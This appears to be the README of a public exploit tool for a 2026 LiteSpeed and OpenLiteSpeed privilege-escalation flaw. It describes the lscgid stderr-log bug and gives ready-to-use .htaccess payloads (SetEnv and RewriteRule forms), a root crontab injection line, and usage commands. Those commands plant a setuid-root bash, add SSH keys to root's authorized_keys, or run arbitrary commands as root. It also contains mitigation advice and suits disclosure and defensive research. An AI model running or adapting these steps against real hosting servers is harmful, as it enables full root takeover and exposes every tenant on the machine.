# litespeed-stderr-root

Privilege escalation from a shared-hosting user to root on LiteSpeed Enterprise 6.3.4 through the internal `LS_STDERR_LOG` variable.

**CVE-2026-163990** — CVSS 4.0: 7.7 HIGH (`CVSS:4.0/AV:N/AC:L/AT:P/PR:L/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N`), CWE-669. Found by Kaan Gümüş.

The exploit is a single Python 3 file with no dependencies: `lsws_stderr_root.py`.

## Summary

LiteSpeed's CGI helper, `lscgid`, runs as root and drops privileges only after setting up the CGI's stderr. The path used for that stderr file comes from an internal variable, `LS_STDERR_LOG`, which a hosting user can set from `.htaccess` with `SetEnv`. `lscgid` then opens the supplied path as root and points the CGI's stderr at it. A CGI script can therefore write attacker-controlled content into any existing root-owned file, such as `/etc/crontab`.

Because the CGI itself still runs as the hosting user, the only capability needed is CGI execution plus `.htaccess` overrides, both of which are standard on DirectAdmin/cPanel shared hosting.

Tested on LiteSpeed Enterprise 6.3.4 with CloudLinux and DirectAdmin. OpenLiteSpeed 1.9.2 is affected by the same flaw through a slightly different `.htaccess` vector (see below). Fixed in LiteSpeed Enterprise 6.3.7 Build 0 (14 September 2026) and OpenLiteSpeed 1.9.3.

DirectAdmin is not a requirement; it was only the environment used for testing. The defaults `--ftp-dir public_html` and `/home/<ftp-user>` match its layout and can be changed with `--ftp-dir` and `--home` for cPanel, Plesk or custom setups.

## Requirements

- LiteSpeed Enterprise/ADC with `lscgid` handling CGI (verified on 6.3.4), or OpenLiteSpeed < 1.9.3 (verified on 1.9.2).
- A virtual host with CGI enabled where the site user may set `Options +ExecCGI`, `AddHandler` and `SetEnv` from `.htaccess` (`.htaccess` overrides allowed). Sites that only run PHP through `lsphp` and disable external CGI scripts do not reach the vulnerable code path.
- An existing root-owned, non-symlink file that cron parses, such as `/etc/crontab`.
- A way to write files into the docroot (FTP, SFTP, file manager) and reach the site over HTTP(S).


## Technical details

`lscgid` stores the request's parsed environment in a struct. The stderr log path is at offset `+0xa0` and is populated from the `LS_STDERR_LOG` variable. `SetEnv` entries from `.htaccess` are merged into the same environment, so a user-controlled value reaches the field.

In `execute_cgi()`, `lscgid` calls `fixStderrLogPermission()` **before** `apply_uid_stderr()` drops the user and group. The path check is:

- the file must exist,
- it must be a regular file (symlinks are rejected),
- it must be owned by a different uid than the requesting user (`st_uid != req->uid`, and the requester is not uid 0).

If those pass, it calls `open(path, O_WRONLY|O_CREAT, 0644)` as root and `dup2()`s the result onto fd 2. The file is opened **without** `O_TRUNC` and without `O_APPEND`, so the CGI's stderr is written starting at offset 0 of the file, overwriting the original contents from the beginning.

### OpenLiteSpeed 1.9.2

The same `LS_STDERR_LOG` handling exists in OpenLiteSpeed's `lscgid` 1.9.2. Differences:

- `.htaccess` in OLS follows the rewrite syntax rather than Apache's `SetEnv`:

  ```apache
  Options +ExecCGI
  AddHandler cgi-script .cgix
  RewriteEngine On
  RewriteRule ^ - [E=LS_STDERR_LOG:/etc/crontab]
  ```

- The path check uses `lstat()`: the target must be an existing regular file, not a symlink, and `st_uid != m_uid && m_uid > 0`.
- The file is opened with `O_WRONLY|O_APPEND`, so the overwrite starts at the current end of the file instead of offset 0. An upper cron file whose contents can be appended to without breaking it, or a target that cron tolerates trailing entries in, is needed for the same effect.

Fixed in OpenLiteSpeed 1.9.3.

## Exploit flow

1. Upload `x.cgix` (a CGI script) and `.htaccess` into a subdirectory of the docroot:

   ```apache
   Options +ExecCGI
   AddHandler cgi-script .cgix
   SetEnv LS_STDERR_LOG /etc/crontab
   ```

2. Upload the root payload to `~/.lsroot.sh` (owned by the hosting user).
3. Request `/subdir/x.cgix` over HTTPS with the vhost name in the `Host` header. The CGI prints `ok` to stdout and writes the following to stderr:

   ```
   * * * * * root /bin/bash /home/<user>/.lsroot.sh
   ```

   `lscgid` places that line at the start of `/etc/crontab` (followed by newline padding to overwrite the rest of the old file).
4. Within a minute `crond` runs `~/.lsroot.sh` as root. The payload records the result in `~/.lsroot.done`, restores `/etc/crontab` to a working default, runs the requested actions, and deletes itself.

## Usage

From the attacker's machine (FTP + HTTPS):

```sh
python3 lsws_stderr_root.py \
    --host 203.0.113.10 --vhost example.com \
    --ftp-user hostinguser --ftp-pass 'secret' \
    --suid --ssh-pubkey ~/.ssh/id_ed25519.pub
```

Already have a shell as the hosting user on the server:

```sh
python3 lsws_stderr_root.py --local --vhost example.com --suid
```

Options:

| Option | Meaning |
| --- | --- |
| `--target PATH` | Root-owned cron file to overwrite. Default `/etc/crontab`. Must exist, be owned by root and not be a symlink. |
| `--dir NAME` | Docroot subdirectory for the CGI files. Default random `.lspXXXXXX`. |
| `--cmd 'CMD'` | Extra shell line executed as root by the payload. |
| `--suid [PATH]` | Copy `/bin/bash` to `PATH` (default `/tmp/.lsbash`) with setuid root. |
| `--ssh-pubkey FILE` | Add the public key(s) in `FILE` to `/root/.ssh/authorized_keys`. |
| `--local` | Run on the server as the hosting user; write the files directly instead of using FTP. |
| `--webroot PATH` | Docroot for local mode (default `~/public_html`). |
| `--ftp-dir NAME` | Docroot relative to the FTP root (default `public_html`). |
| `--ftp-tls` | Use explicit FTPS. |
| `--http` | Trigger over plain HTTP instead of HTTPS (HTTPS is the default). |
| `--timeout SEC` | Time to wait for cron (default 150). |
| `--keep` | Keep the uploaded CGI directory after success. |

At least one of `--suid`, `--ssh-pubkey` or `--cmd` is required.

Example that only proves root and leaves a marker:

```sh
python3 lsws_stderr_root.py --host 203.0.113.10 --vhost example.com \
    --ftp-user hostinguser --ftp-pass 'secret' \
    --cmd 'id > /home/hostinguser/rooted.txt'
```

After a successful run:

- `~/.lsroot.done` contains the `id` output of the root payload,
- `~/.lsroot.log` contains the payload log,
- `~/.lsroot.sh` is removed by the payload,
- the uploaded CGI directory is removed unless `--keep` is given.

## Notes

- The target file is overwritten from offset 0 without truncation. If it is a file the exploit has no default for, its contents are destroyed. The payload restores known defaults for `/etc/crontab`, `/etc/cron.d/0hourly` and `/etc/cron.daily/logrotate` when one of those is used as `--target`.
- The payload may run more than once (for example when more than one cron daemon parses the file). It is written to be idempotent and deletes itself before exiting.
- `SetEnv` from a subdirectory `.htaccess` is enough; the docroot `.htaccess` does not need to be touched.
- On Windows with Git Bash, absolute paths passed to `--target` get rewritten by MSYS path conversion. Prefix the command with `MSYS_NO_PATHCONV=1`.

## Mitigation

- Upgrade to LiteSpeed Enterprise/ADC 6.3.7 or later, or OpenLiteSpeed 1.9.3 or later.
- If upgrading is not possible, disable `.htaccess` overrides for untrusted users (`AllowOverride None`) or disable CGI execution for them.
- A hosting-wide workaround is to not let user-owned `.htaccess` set environment variables consumed by the server's own CGI launcher.

## References

- CVE-2026-163990 — https://www.cve.org/CVERecord?id=CVE-2026-163990
- LiteSpeed Enterprise release log — https://www.litespeedtech.com/products/litespeed-web-server/release-log
- OpenLiteSpeed v1.9.3 release notes — https://github.com/litespeedtech/openlitespeed/releases/tag/v1.9.3

## Disclaimer

This code is provided for authorized security testing, CTF challenges and defensive research only. Do not use it against systems you do not own or have written permission to test.
